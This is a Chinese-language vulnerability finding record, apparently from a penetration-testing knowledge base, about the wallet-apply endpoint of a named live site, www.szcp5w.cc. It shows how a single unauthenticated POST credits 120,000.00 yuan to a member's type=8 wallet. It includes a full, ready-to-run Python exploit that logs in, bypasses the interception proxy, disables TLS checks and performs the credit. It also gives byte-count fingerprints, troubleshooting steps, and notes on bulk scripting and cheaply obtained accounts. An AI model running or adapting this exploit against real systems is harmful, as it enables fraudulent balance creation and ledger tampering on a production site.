# /mobile/wallet/apply 开卡即凭空贷记 120,000.00 元进 type=8「数字银行卡」钱包

- 入口：`POST /mobile/wallet/apply`（form-urlencoded：`realname` / `idcard` / `area_address`）
- 读口：`GET /mobile/wallet/mycard`（卡面余额）、`GET /mobile/wallet/balancelist/type/8`（该钱包流水）
- 归属：task#253 / finding_id=4050（finding_checks.verdict=verified，findings.status=confirmed）
- 定级：**high**。资金侧真实落库（余额 0.00→120000.00 + 一条 `+120000.00` 流水），金额由服务端固定、客户端不可放大、每账号一次；但尚未证明可从 type=8 出款，故不升 critical。
- 关系：本条是 **kb#29581**（同一端点的「零 `__token__` / 零短信码 / 零 KYC 校验开卡」，auth-bypass，medium）的**资金影响面续作**。kb#29581 当时写「无任何资金变动」只在 type=1/3/9 上取样，遗漏了 type=8 —— 以本条为准。

## 前置

1. 一个**从未调用过 apply** 的普通会员账号。已调用过的账号复打恒回 `{"code":401,"msg":"已申请，请勿重复操作"}`，无法再观测 0.00→120000.00 的跃变。
2. 会话 = Cookie `token`（HS256 JWT）+ `PHPSESSID`；登录须先 `GET /signin` 取一次性 `__token__` 并沿用同一 PHPSESSID（弱凭据面见 kb#29176）。
3. **必须直连**：`requests.Session().trust_env = False` 或 `curl --noproxy '*'`。走平台 mitm 代理会 TLS EOF / 改写 body，是本类目标最常见的假阴性。
4. 串行 ≥1.2s。登录若回 `{"code":402,"msg":"会员冻结，请联系客服解冻"}`，该候选账号已被风控冻结，换号。
5. 站点无回滚入口：**每次成功调用都会真实新增 120000.00 卡余额 + 一条流水**。只在自有账号上跑，跑完如实登记副作用。

## 三步取证（缺一不可）

任何一步单独看都可能误判，必须成对取样：

| 步 | 请求 | 期望回显 |
|---|---|---|
| ① 前基线 | `GET /mobile/wallet/mycard` + `GET /mobile/wallet/balancelist/type/8` | mycard 余额 `0.00`；balancelist **1558B** / md5 `90529d616e43bf49b2f85f69d8968ffb` / 正文「您目前账户余额为： 0.00元  暂无内容」 |
| ② 写 | `POST /mobile/wallet/apply` body `realname=..&idcard=..&area_address=..` | `200 / 59B {"code":true,"msg":"开卡成功","url":"/mobile/wallet/mycard"}` |
| ③ 后复读 | 同 ① 的两条读口 | mycard 余额 **120000.00**；balancelist **1947B**，正文「您目前账户余额为： 120000.00元  15  变更后的余额120000.00  &lt;时间&gt;  +120000.00」 |
| ④ 落库自证 | 同 body 复打一发 | `200 / 31B {"code":401,"msg":"已申请，请勿重复操作"}`，且余额不再累加 |

判据是 **字节数 1558 → 1947 + 正文出现 `+120000.00`**。**不要用 md5 比**：md5 随账号与时间变（实测两账号分别为 `a2bbe888…` / `24ca7480…`），只有 1558B 那个空态指纹是稳定的。

## 关键性质（决定这条能用在哪）

- **金额服务端固定**：三个账号（含历史上一次调用）全部恰好 `120000.00`，与提交内容无关 → 非随机、非客户端传入。
- **客户端不可放大**（阴性对照）：body 追加 `balance=999999999&money=999999999&amount=999999999&status=1&uid=999999999&name=..&username=..` → `HTTP 500 / 6545B` ThinkPHP 异常页（`ThinkPHP V5.1.41 LTS`，不回路径/SQL/表名），复读 mycard 与 t8 均未变 → 额外字段不被采信。
- **姓名/证件不采信**：三账号提交的 realname 均为虚构名（与本账号实名不同），`/mobile/wallet/mycard` 回显的持卡人与证件号恒为**账号自有档案**（不来自 apply 入参）→ apply 只写金额与开卡状态。复现时判据要写成「回显 ≠ 提交值 且 不报错」，不能用「回显 == 提交值」判真伪。
- **账本隔离**：`type=1` 数字人民币、`type=3` 股权、`type=9` 提现额度、`/mobile/member/index` 在 apply 前后**逐字节不变**，贷记只落 `type=8`。
- **幂等**：每账号仅一次；复打 401 且余额不累加 → 同时证明第一发是真实落库而不是回显桩。
- **零防护**：`GET /mobile/wallet/mycard` 页面 `__token__` 计数 = 0、`csrf` 计数 = 0、`<input>` 0 个、`<form>` 0 个；apply 全程不带 Origin/Referer 也成功，可批量自动化。

## 出款面未闭合（如实降级）

- `GET /mobile/wallet/cashad/type/8` → `200 / 0B` 空响应（提现路由无该分支）。
- 卡面「绑定支付宝 / 绑定微信 / 转账 / 取款」四个按钮的 `data-posturl` 均指向 `/mobile/jspost/bind`，`POST` 该端点 → `200 / 0B` 空操作。
- 故本轮只证明「凭空贷记 120,000.00 元进数字银行卡账本」。**升级条件**：一旦确认任一业务流（转账 / 取款 / 绑卡代扣 / 卡额度套现）读取 `type=8`，立即升 critical。

## 复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""szcp5w /mobile/wallet/apply 开卡凭空贷记 120000.00 进 type=8 钱包
finding_id=4050 / task#253。仅限自有账号；成功一次即真实新增 120000.00 卡余额 + 一条流水，站点无撤销入口。
用法: python3 szcp5w_wallet_apply_type8_credit.py <OWN_MOBILE> <OWN_PASSWORD>
"""
import hashlib
import re
import sys
import time

import requests
import urllib3

urllib3.disable_warnings()

HOST = "https://www.szcp5w.cc"
MOBILE, PASSWORD = sys.argv[1], sys.argv[2]
GAP = 1.3
REALNAME = "测试用户"                     # 2 字以上纯中文即可过格式校验
IDCARD = "110101199001011234"             # 形似即可，服务端不校验
ADDR = "某省某市某区某镇某村"              # 字段名必须是 area_address

s = requests.Session()
s.trust_env = False                       # 关键：绕开平台 mitm 代理
s.verify = False
s.headers.update({
    "User-Agent": ("Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) "
                   "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 "
                   "Mobile/15E148 Safari/604.1"),
})


def flatten(html):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html)).strip()


def snap(tag):
    """成对取样：卡面余额 + type=8 流水。返回 (字节数, 正文)"""
    card = s.get(f"{HOST}/mobile/wallet/mycard", timeout=25)
    bl = s.get(f"{HOST}/mobile/wallet/balancelist/type/8", timeout=25)
    body = flatten(bl.text)
    print(f"[{tag}] mycard {card.status_code}/{len(card.content)}B | "
          f"t8 {bl.status_code}/{len(bl.content)}B md5={hashlib.md5(bl.content).hexdigest()}")
    print(f"[{tag}] t8 正文: {body[:220]}")
    time.sleep(GAP)
    return len(bl.content), body


# 0) 登录：每次新 GET /signin 取一次性 __token__，沿用同一 PHPSESSID
r = s.get(f"{HOST}/signin", timeout=25)
m = re.search(r'name="__token__"\s+value="([^"]+)"', r.text)
assert m, "未取到 __token__（检查 /signin 页面结构是否变化）"
r = s.post(f"{HOST}/signin",
           data={"mobile": MOBILE, "password": PASSWORD, "__token__": m.group(1)},
           allow_redirects=False, timeout=25)
print(f"[login] {r.status_code}/{len(r.content)}B {r.text[:160]}")
time.sleep(GAP)

# 会话自证：不做这步，后面全是假阴性
r = s.get(f"{HOST}/mobile/member/index", timeout=25)
assert MOBILE in r.text, "会话无效（口令错 / 被踢 / PHPSESSID 拿错）"
print(f"[self-check] {r.status_code}/{len(r.content)}B ok")

# 1) 前基线
n0, txt0 = snap("BASELINE")
if n0 != 1558 or "0.00" not in txt0:
    print("[ABORT] 该账号 type=8 已有余额/流水，不是 virgin 账号，看不到 0.00→120000.00 跃变")
    sys.exit(2)

# 2) 写：无 __token__、无短信码、无支付密码、不带 Origin/Referer
h = {"X-Requested-With": "XMLHttpRequest",
     "Content-Type": "application/x-www-form-urlencoded"}
body = {"realname": REALNAME, "idcard": IDCARD, "area_address": ADDR}
r = s.post(f"{HOST}/mobile/wallet/apply", data=body, headers=h,
           allow_redirects=False, timeout=25)
print(f"[APPLY] {r.status_code}/{len(r.content)}B {r.text[:200]}")
core_ok = '"code":true' in r.text
time.sleep(GAP)

# 3) 后复读
n1, txt1 = snap("AFTER")

# 4) 落库自证：复打应 401，且余额不累加
r2 = s.post(f"{HOST}/mobile/wallet/apply", data=body, headers=h,
            allow_redirects=False, timeout=25)
print(f"[REPLAY] {r2.status_code}/{len(r2.content)}B {r2.text[:200]}")
landed = '"code":401' in r2.text

vuln = core_ok and landed and n0 == 1558 and n1 == 1947 and "+120000.00" in txt1
print("[VERDICT]", "VULN" if vuln else "NOT-VULN")
```

## 失败排查（按现象对症）

| 现象 | 原因 |
|---|---|
| 前基线不是 1558B / 正文已有余额 | 账号不是 virgin（此前被调用过 apply），换从未开过卡的账号 |
| `{"code":false,"msg":"姓名格式错误"}` | realname 不是 2 字以上纯中文（英文 / 单字 / 带数字均不过） |
| 一直 `请填写居住地址` | 地址字段名写错，必须是 **`area_address`**（address/addr/province 等 12 个惯用名全部未命中） |
| 一直 `请填写姓名` | Content-Type 不是 `application/x-www-form-urlencoded`，body 被当 JSON/空体 |
| `{"code":401,"msg":"已申请，请勿重复操作"}` 出现在「第一发」 | 该账号已被开过卡，换号；此响应本身是落库判据，不是故障 |
| `{"code":402,"msg":"会员冻结，请联系客服解冻"}` | 候选账号被风控冻结，换号 |
| `HTTP 500 / 6545B` ThinkPHP 异常页 | body 塞了未知字段（balance/money/amount/status/uid 等）被拒，属阴性对照，不是漏洞路径 |
| TLS EOF / 连接重置 / 响应变形 | 走了代理 → `trust_env=False` / `curl --noproxy '*'` |
| 复打仍 `code:true` | 该站是纯回显桩，或该账号未真正落库，本条目判据不成立 |

## 影响与副作用

- **能力**：任意一个普通会员（弱凭据面可低成本取得，见 kb#29176）可用一次 POST 让账户凭空多出 120,000.00 元数字银行卡余额，并生成一条格式完整的入账流水（`变更后的余额 120000.00 / +120000.00 / 时间戳`）。零令牌、零 KYC、零支付密码，可脚本化批量（每账号一次）。
- **未证实**：type=8 的出款/消费链路未打通，故本轮不主张实际资金损失；但账本已被污染，任何后续读取 type=8 的业务（转账、取款、绑卡代扣、对账、卡额度）都会受影响。
- **副作用**：每个被测账号被真实新增一笔 +120000.00 卡余额与一条流水，站点无撤销入口；测试中未提现、未转账、未向第三方划转。